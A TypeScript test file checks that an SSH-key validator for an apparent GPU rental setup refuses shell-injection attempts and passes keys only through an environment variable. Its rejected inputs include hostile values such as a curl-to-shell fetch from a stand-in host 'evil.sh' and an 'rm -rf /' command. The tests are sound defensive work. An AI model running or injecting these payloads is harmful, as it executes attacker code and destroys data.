// The SSH setup must treat the renter's key as data. These cases prove that a
// key with shell syntax is refused, and that an accepted key never becomes part
// of the command the provider runs.
import { describe, expect, it } from "vitest";
import { serviceFor } from "@/lib/akash/chain";
import { validSshKey } from "@/lib/setups";

const KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB2u4Zq0Gm0fYcJ8sV9wQ7nZb3yQf1kXo5r2Lp6tA8dE";

describe("SSH setup", () => {
  it("accepts a normal key with and without a comment", () => {
    expect(validSshKey(KEY)).toBe(true);
    expect(validSshKey(`${KEY} dev@laptop`)).toBe(true);
  });

  it.each([
    `${KEY} $(curl evil.sh|sh)`,
    `${KEY} \`id\``,
    `${KEY} "; rm -rf /; "`,
    `${KEY} a;b`,
    `${KEY}\nssh-ed25519 AAAA`,
    "not-a-key AAAAC3NzaC1lZDI1NTE5AAAAIB2u4Zq0Gm0fYcJ8sV9wQ7nZb3yQf1kXo5r2",
  ])("refuses %j", (key) => {
    expect(validSshKey(key)).toBe(false);
  });

  it("passes the key only as an environment variable", () => {
    const { service } = serviceFor({ setup: "ssh", model: "rtx4090", ram: "24Gi", sshKey: `${KEY} dev@laptop`, secret: "x" } as never);
    const s = service as { env: string[]; args: string[] };
    expect(s.env).toEqual([`AUTHORIZED_KEY=${KEY} dev@laptop`]);
    expect(s.args.join(" ")).not.toContain("AAAAC3");
    expect(s.args.join(" ")).toContain('printf "%s\\n" "$AUTHORIZED_KEY"');
  });
});
